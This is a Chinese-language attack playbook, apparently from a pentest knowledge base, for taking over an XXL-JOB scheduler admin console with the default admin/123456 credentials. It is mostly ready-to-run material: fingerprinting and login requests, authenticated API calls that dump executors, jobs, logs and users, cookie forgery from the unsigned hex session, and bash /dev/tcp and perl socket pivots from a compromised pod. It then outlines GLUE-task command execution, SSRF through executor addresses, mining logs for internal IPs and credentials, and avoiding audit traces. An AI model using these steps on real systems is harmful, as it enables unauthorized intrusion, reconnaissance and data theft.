# XXL-JOB 调度中心默认口令 admin/123456 → 管理后台接管

## 0. 前置条件
- `xxl-job-admin` 可达。默认 `8080`，context path 固定 `/xxl-job-admin`；实际环境常见反代到 80/443，或换 8081/9090/8088 等端口，先扫端口再看 404 页里有没有 `xxl-job-admin`。
- 目标**未修改**安装默认管理员口令 `admin/123456`（XXL-JOB 开源版默认账号即 admin/123456，内网/私有化部署极易遗留）。
- 登录接口无图形验证码、无失败锁定 → 可以串行小字典（`admin/admin`、`admin/admin123`、`123456/123456`、`admin/xxljob`）。
- 打内网目标时目标通常无公网路由，需从已控 Pod/跳板发起；无 curl 时用 `bash /dev/tcp` 或 perl `IO::Socket::INET`（Step 5）。

## 1. 指纹与版本
```bash
curl -sS --noproxy '*' http://TARGET:8080/xxl-job-admin/toLogin
```
判据：
- HTTP 200，HTML 含 `<title>任务调度中心</title>`；
- 版本从页面引用的 i18n 资源里取（如 `/xxl-job-admin/static/js/i18n/zh_CN.js`），字段形如 `admin_version:"3.0.0"`。
- 对照：若 `/xxl-job-admin/` 直接 302 到 `toLogin`，同样说明是调度中心而不是别的管理后台。
- 旁证：`GET /xxl-job-admin/actuator/health` → `200 {"status":"UP"}`（不少部署没关 actuator）。

## 2. 默认口令登录（一发定案）
```http
POST /xxl-job-admin/login HTTP/1.0
Host: 10.2.128.106:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

userName=admin&password=123456&ifRemember=on
```
（Content-Length 按 body 实际字节数算，上面这串是 44。）

命中回显：
```http
HTTP/1.1 200
Set-Cookie: XXL_JOB_LOGIN_IDENTITY=<hex(JSON)>
Content-Type: application/json

{"code":200,"msg":null,"content":null}
```

失败对照（必须做一次，排除误判）：
```json
{"code":500,"msg":"账号或密码错误","content":null}
```
注意：XXL-JOB 的成功/失败都是 HTTP 200，**判据看 body 的 code 和有没有 Set-Cookie**，不要看状态码。

## 3. 后台权限确认（证明不是"能登录但没权限"）
带 Cookie 打管理员列表接口，均为 POST + `application/x-www-form-urlencoded`：

```bash
C='XXL_JOB_LOGIN_IDENTITY=<hex>'

# 执行器（执行器组 / appname / registryList）
curl -sS --noproxy '*' -b "$C" -X POST http://TARGET:8080/xxl-job-admin/jobgroup/pageList \
  -d 'appname=&title=&start=0&length=20'
# → {"recordsTotal":2,"data":[{"id":2,"appname":"<业务执行器>","title":"...","addressList":null,"registryList":null},
#                             {"id":1,"appname":"xxl-job-executor-sample"}]}

# 调度任务（Cron / GLUE 模式 / Handler / 触发状态）
curl -sS --noproxy '*' -b "$C" -X POST http://TARGET:8080/xxl-job-admin/jobinfo/pageList \
  -d 'jobGroup=2&triggerStatus=-1&jobDesc=&executorHandler=&author=&start=0&length=10'
# → recordsFiltered=4，含 executorHandler=job.report、scheduleConf="0 0 1 * * ?"、triggerStatus=1

# 调度日志（含执行器回传结果）——最有情报价值的一步
curl -sS --noproxy '*' -b "$C" -X POST http://TARGET:8080/xxl-job-admin/joblog/pageList \
  -d 'jobGroup=2&jobId=0&logStatus=1&filterTime=&start=0&length=10'
curl -sS --noproxy '*' -b "$C" -X POST http://TARGET:8080/xxl-job-admin/joblog/pageList \
  -d 'jobGroup=2&jobId=0&logStatus=-1&filterTime=&start=0&length=10'

# 后台用户（含普通/管理员角色区分）
curl -sS --noproxy '*' -b "$C" -X POST http://TARGET:8080/xxl-job-admin/user/pageList \
  -d 'start=0&length=10'
```

判据：`recordsTotal` / `data` 返回真实记录 → 已取得管理员后台控制权（可新建/编辑/触发任务、改执行器、管理用户、看全量调度日志）。

## 4. 会话 Cookie 结构（可离线伪造的关键点）
`XXL_JOB_LOGIN_IDENTITY` 的值是 **hex(JSON 明文)**，不是签名串也不是加密串：
```json
{"id":1,"username":"admin","password":"e10adc3949ba59abbe56e057f20f883e","role":1,"permission":null}
```
要点：
- `password` 字段是口令的 MD5 —— `e10adc3949ba59abbe56e057f20f883e` 即 `md5("123456")`，可离线印证默认口令。
- `role=1` 为管理员（`0` 为普通用户，只能看不能改）。
- 该实现只做 hex 编解码、无签名校验 → 拿到任一会话值后可改写 `id`/`role` 构造其他用户会话，或直接在同版本集群另一节点复用。
  （本轮仅解码观察，未单独做伪造实测；实战中优先走默认口令登录，伪造作为兜底。）

## 5. 无 curl 的 pivot（bash /dev/tcp / perl 手搓 HTTP/1.0）
在已控容器/Pod 内（常有 bash，无 curl、无 python 网络库）：
```bash
exec 3<>/dev/tcp/10.2.128.106/8080
printf 'POST /xxl-job-admin/login HTTP/1.0\r\nHost: 10.2.128.106:8080\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\n\r\nuserName=admin&password=123456&ifRemember=on' >&3
cat <&3
exec 3<&-
```
镜像里连 bash 都没有时，用 perl 一把梭（实测可用）：
```bash
perl -MIO::Socket::INET -e '
$s=IO::Socket::INET->new(PeerAddr=>"10.2.128.106",PeerPort=>8080,Proto=>"tcp",Timeout=>8) or die "conn\n";
print $s "POST /xxl-job-admin/login HTTP/1.0\r\nHost: 10.2.128.106:8080\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\n\r\nuserName=admin&password=123456&ifRemember=on";
local $/; print <$s>;'
```
带 Cookie 取数据同理，把 `Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>` 加进请求头，`Content-Length` 与 body 严格对齐，body 后紧跟空行结束。串行间隔 ≥1s，别把内网弱口令测试打成扫描。

## 6. 从后台控制权继续往下（标准路径）
- **调度日志 = 内网测绘金矿**：`joblog/pageList` 的 `recordsFiltered` 就是全量历史条数（实测单实例 887510 条）。`logStatus=1`（成功）记录里 `executorAddress` 是真实执行器地址、`triggerMsg` 里常有「执行器-地址列表：[http://10.x.a.b:9999, http://10.x.c.d:9999, ...]」——一次就能拿到多网段执行器 IP 与端口，比扫段省事得多；日志正文还常回显业务参数与异常栈（含库名、第三方凭据片段）。
- **GLUE 任务落码**：管理员可新建 GLUE(Java)/GLUE(Shell)/GLUE(Python) 模式任务，代码由注册的**在线**执行器拉取并在其容器内执行 → 调度中心 takeover 直接等于执行器容器命令执行。**前提是执行器在线，见 §6.1。**
- **执行器地址改写 / 新增执行器**：把执行器地址指到验证机 → 调度中心主动出站回连（验证 server-side request validation、确认出网，另见条目 xxl-job-3x-jobinfo-trigger-addresslist-ssrf-token-leak）；指到内网其他地址 → 借调度中心做内网探测。
- **执行器侧默认令牌**：同一实例的 `/api/registry`、`/api/registryRemove`、`/api/callback` 若仍是 `default_token`，**零登录态**即可匿名伪造/注销执行器注册，见条目 xxl-job-3x-default-accesstoken-registry-callback-forge。
- 顺手读 `jobinfo` 里 `execType=GLUE_*` 的老任务源码，可能已存在可改写的业务代码。

### 6.1 影响边界实测：后台接管 ≠ 命令执行（negative，必读）
一次真实的 3.0.0 实例（已拿到 role=1）呈现如下：
1. `jobgroup/pageList` 里唯一业务执行器 `appname` 的 `addressList`/`registryList` 均为 `null` —— 无存活实例注册；
2. `joblog/pageList&logStatus=-1` 当前记录 `executorAddress=null`、`triggerCode=500`、`msg「调度失败：执行器地址为空」`；
3. 从历史成功日志抠出的 3 个执行器 IP 的 `:9999` 现在全部 **TCP CLOSED**；
4. Nacos 上拉到的新 Pod IP（如业务 app 的两个现网实例）`:9999` 由 **istio-envoy 返回 503 `upstream connect error or disconnect/reset before headers`** —— 只有 sidecar 在监听，上游执行器进程已不存在；对其 `POST /beat`、`POST /run`（GLUE_SHELL `id; hostname`）零响应。

结论与纪律：
- **默认口令后台接管成立，但 GLUE 落码链断在执行器侧**。此时不要创建 GLUE 任务、不要改既有任务/执行器配置——零收益且留下审计痕迹；能力边界如实写「调度控制面 + 内网拓扑/日志数据的非预期读取与篡改」，不要写成「服务器失陷」。
- 判定在线执行器只需两问：`registryList` 是否非空；从日志抠出的地址 `POST /beat`（带 `XXL-JOB-ACCESS-TOKEN: default_token`）是否回 `{"code":200}` 而非 503/连接拒绝。**503 来自 Envoy 不是执行器**，别误判为「执行器还活着」。
- 后续若执行器恢复注册（例如业务重新扩容），同一后台会话可直接补做 GLUE 落码，无需重新拿权限——所以拿到后台后应保存 Cookie/凭据并记录已侦察到的地址清单。

## 7. 失败常见原因
| 现象 | 原因 |
|---|---|
| 返回 HTML 挑战页 / 假 200 JSON | 本机有系统代理，必须 `curl --noproxy '*'` 或 `requests trust_env=False` |
| `{"code":500,"msg":"账号或密码错误"}` | 口令非默认；换小字典或先从 Nacos/配置文件里抠 `xxl.job.*` 口令 |
| 302 到 `/toLogin` 且带 Cookie 也跳 | Cookie 截断/未带全（值很长，注意 shell 引号）；或节点间未共享会话、context path/端口填错 |
| 登录成功但列表接口 200 空 data | 用的是普通用户（`role=0`）会话；需管理员账号 |
| 连接超时 | 内网目标无路由，换已控 Pod/跳板 + `/dev/tcp`；或端口不是 8080 |
| 后台可用但 GLUE 任务不执行 | 执行器不在线：`registryList=null` / 日志 `executorAddress=null` / `:9999` 503(Envoy 或 TCP CLOSED)，见 §6.1 |
| `/api/registry` 带 token 仍 500 | token 不是 default_token；或该实例已改 `xxl.job.accessToken`（去 Nacos 配置里核对） |